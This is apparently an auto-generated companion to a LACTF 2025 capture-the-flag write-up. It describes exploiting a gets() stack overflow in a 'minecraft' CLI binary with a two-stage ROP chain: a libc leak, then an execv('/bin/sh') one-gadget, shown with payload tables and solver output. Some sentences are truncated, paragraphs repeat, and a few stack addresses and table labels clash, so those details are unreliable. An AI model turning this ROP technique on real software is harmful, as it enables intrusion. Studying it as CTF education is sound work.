# minecraft

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-197CEDC9D2D1AF4F`
> Repository: CUCTF/ctf-writeups
> Original path: lactf-2025/pwn/minecraft/README.md
> Source: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/lactf-2025/pwn/minecraft/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Lactf 2025
**Difficulty:** 

## Description

This challenge provides a Linux CLI program with a stack buffer overflow vulnerability that is exploited by building and executing a two-stage ROP chain which launches a remote shell. Challenge Artifacts: chall/chall: vulnerable 64-bit ELF executable provided by challenge authors chall/chall.c: vulnerable source code provided by challenge authors chall/libc.so.6: libc binary dynamically linked with chall chall/ld-linux-x86-64.so.2: ld-linux binary used to run and link chall Solution Artifacts: solve.py: pwntools exploit script that executes /bin/sh via a ROP chain chall-gadgets.txt: ROP gadgets in chall/vuln found with ROPgadget libc-gadgets.txt: ROP gadgets in chall/libc.so.6 found with ROPgadget Dockerfile: container image build file configured with vulnerable program and debugging environment

## Concept

The source chall/chall.c includes a vulnerable stack buffer overflow on line 33, where it makes a call to gets which reads user input into a local stack variable char world_name[64]. The libc gets function is inherently insecure, as it reads bytes from stdin to its output buffer in memory unconditionally until it finds a newline. As a result, with the right sequence of input an attacker controlling stdin can reach the gets call and provide a payload line longer than the expected 64 bytes, which will overwrite the stack frame of the main function. Without stack canaries enabled, this allows the attacker to gain control of execution via a ROP chain.

## Objective

Reproduce the documented solution for minecraft and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Context
- Context (command 2)
- Stage 1: Libc Leak
- Stage 2: Remote Shell

## Tools

python, pwntools, gdb, checksec, file, docker

## Phases

### analysis: Context

The minecraft challenge authors provide a domain and port to connect to the challenge, a copy of the compiled chall binary that is running, the libc.so.6 binary it is dynamically linked against, and the binary source code chall.c. The program is a simple CLI-based 'minecraft' game, where the user inputs options into a CLI menu. With a certain set of inputs, the game includes a path which allows the user to input a 'world name' string: The binary is a 64-bit x86 ELF executable, which is dynamical

```bash
./chall/chall

M I N C E R A F T

1. Singleplayer
2. Multiplayer
1
Creating new world
Enter world name:
AAAAAAAAAA
```

### analysis: Context (command 2)

The minecraft challenge authors provide a domain and port to connect to the challenge, a copy of the compiled chall binary that is running, the libc.so.6 binary it is dynamically linked against, and the binary source code chall.c. The program is a simple CLI-based 'minecraft' game, where the user inputs options into a CLI menu. With a certain set of inputs, the game includes a path which allows the user to input a 'world name' string: The binary is a 64-bit x86 ELF executable, which is dynamical

```bash
file chall/chall
chall/chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=85733c251d84d09de2cc21c10b82f13adf2b9878, for GNU/Linux 3.2.0, not stripped

checksec chall/chall
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

### analysis: Stage 1: Libc Leak

To leak libc, solve.py first navigates to the vulnerable gets call (just after the "Enter world name:" prompt) in the main function, and sends the initial payload. The stack just before the overflow, when RIP points to the vulnerable call gets instruction, looks like this (assuming RSP=0x7ff000): is writing into the local variable world_name on the top of the stack. However, gets will happily overwrite beyond world_name and into the stack frame if an appropriately sized payload is provided. The

**Expected:** [0xxxxxxx] [-------- previous stack frames -------]
[0x7ff048] [------ saved ret addr (8 bytes) ------]
[0x7ff040] [-------- saved rbp (8 bytes) ---------] 
...

[0xxxxxxx] [-------- previous stack frames -------]  
[0x7ff050] [--------- main+0x87 inst addr --------] (...  
[0x7ff048] [--------- read_int func addr ---------]  ROP chain
[0x7ff048] [---------- nop gadget addr -----------]  ...)
[0x7ff040] [----- second stack (0x404e00) --------]

### exploitation: Stage 2: Remote Shell

The second stage starts with solve.py building the second payload which launches /bin/sh. This payload again uses ROP gadgets, but now can incorporate those from libc (which are much more numerous and complex). To use a libc gadget, solve.py uses its constant offset relative to the leaked base address, and then adds that address to calculate an absolute address. After building the payload, solve.py sends it to the second gets call. This call writes the payload bytes to rbp-0x40, which normally p

**Expected:** Original Stack (fully 'rolled up'):

[0xxxxxxx] [-------- previous stack frames -------]  <-- rsp
[0x7ff050] [--------- main+0x87 inst addr --------] 
[0x7ff048] [--------- read_int func addr ---------] 
[0x7ff048] [---------- nop gadget addr -----------]  
[0x7ff040] [----- second stack (0x404e00) --------] 
[0x7ff038] [--------- padding 'A' bytes  ---------|
[0x7ff030] |--------- padding 'A' bytes  ---------|
[0x7ffxxx] |---------         ...        ---------| 
[0x7ff000] |--------- padding 'A' bytes  ---------]

...

Second stack: 

[0x404e18] [-------- execv "/bin/sh" addr --------]
[0x404e1A] [-------- pop rdi value (NULL) --------]
[0x404e18] [-------- pop_rdi gadget addr ---------]
[0x404e10] [-------- pop r13 value (NULL) --------]
[0x404e0A] [------- pop rbp value (0x404f00) -----]
[0x404e08] [------- pop_rbp_r13 gadget addr ------]  
[0x404e00] [--- unused saved rbp (0xdeadbeef) ----] <-- rbp
[0x404df8] [--------- padding 'A' bytes  ---------|
[0x404dc0] |---

### analysis: Payload Structures

Payload 1

Documented artifact:
---------------------------------------------------------
| Component                     | Value     | Size      |
---------------------------------------------------------
| Padding 'A' bytes             | 'A'*64    | 64 bytes  |
| 'Second stack' address        | 0x404e00  | 8 bytes   |
| NOP gadget address            | 0x4010ef  | 8 bytes   |
| read_int function address     | 0x401176  | 8 bytes   |
| main+087 inst. address        | 0x401234  | 8 bytes   |
---------------------------------------------------------

### analysis: Payload Structures (command 2)

Payload 1

Documented artifact:
-------------------------------------------------------------
| Component                     | Value             | Size  |
-------------------------------------------------------------
| Padding 'A' bytes             | 'A'*64        | 64 bytes  |
| Unused saved rbp              | 0xdeadbeef    | 8 bytes   |
| pop rbp pop r13 gadget addr   | libc+0xfea7c  | 8 bytes   |
| rbp address (writable)        | 0x404f00      | 8 bytes   |
| r13 value                     | NULL (0x0)    | 8 bytes   |       
| pop rdi gadget address        | libc+0x277e5  | 8 bytes   |
| rdi value                     | NULL (0x0)    | 8 bytes   | 
| execv "one gadget" address    | libc+0xd511f  | 8 bytes   |
-------------------------------------------------------------

### analysis: Configuration Notes

Use container for development: Execute solution script against local target in container: Execute solution script and start GDB for debugging target locally in container, writing pwntools debugging context to stdout: Execute solution script against remote target (assuming instance running remotely and solve.py includes correct domain/port):

```bash
docker build -t lactf-minecraft -f Dockerfile
docker run --rm -it -v $(pwd):/ctf lactf-minecraft /bin/tmux
```

### analysis: Configuration Notes (command 2)

Use container for development: Execute solution script against local target in container: Execute solution script and start GDB for debugging target locally in container, writing pwntools debugging context to stdout: Execute solution script against remote target (assuming instance running remotely and solve.py includes correct domain/port):

```bash
python3 solve.py
[+] Starting local process '/ctf/chall/ld-linux-x86-64.so.2': pid 16
Press enter to start exploit
Building payload 1...
Payload 1 bytes:

Payload 1 length:  96
Sending first payload...
Navigating to return...
Ret into the payload...
Sending GOT address to leak puts...
Leaked puts address (in libc):  0x7b2386677980
Building payload 2...
Libc base:  0x7b2386600000
pop_rbp_r13_addr:  0x7b23866fea7c
pop_rdi_addr:  0x7b23866277e5
one_gadget_addr:  0x7b23866d511f
Payload 2 bytes:

Payload 2 length:  120
Sending second payload...
Opening shell...
[*] Switching to interactive mode

cat chall/flag.txt
THIS_IS_THE_FLAGTHIS_IS_THE_FLAGTHIS_IS_THE_FLAGTHIS_IS_THE_FLAG
$
```

### analysis: Configuration Notes (command 3)

Use container for development: Execute solution script against local target in container: Execute solution script and start GDB for debugging target locally in container, writing pwntools debugging context to stdout: Execute solution script against remote target (assuming instance running remotely and solve.py includes correct domain/port):

```bash
python3 solve.py GDB LOG
```

## Source

- Repository: `CUCTF/ctf-writeups`
- Path: `lactf-2025/pwn/minecraft/README.md`
- Commit: `735ab9bae56924b6ef14323a8f57b96076d0c19c`
- URL: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/lactf-2025/pwn/minecraft/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
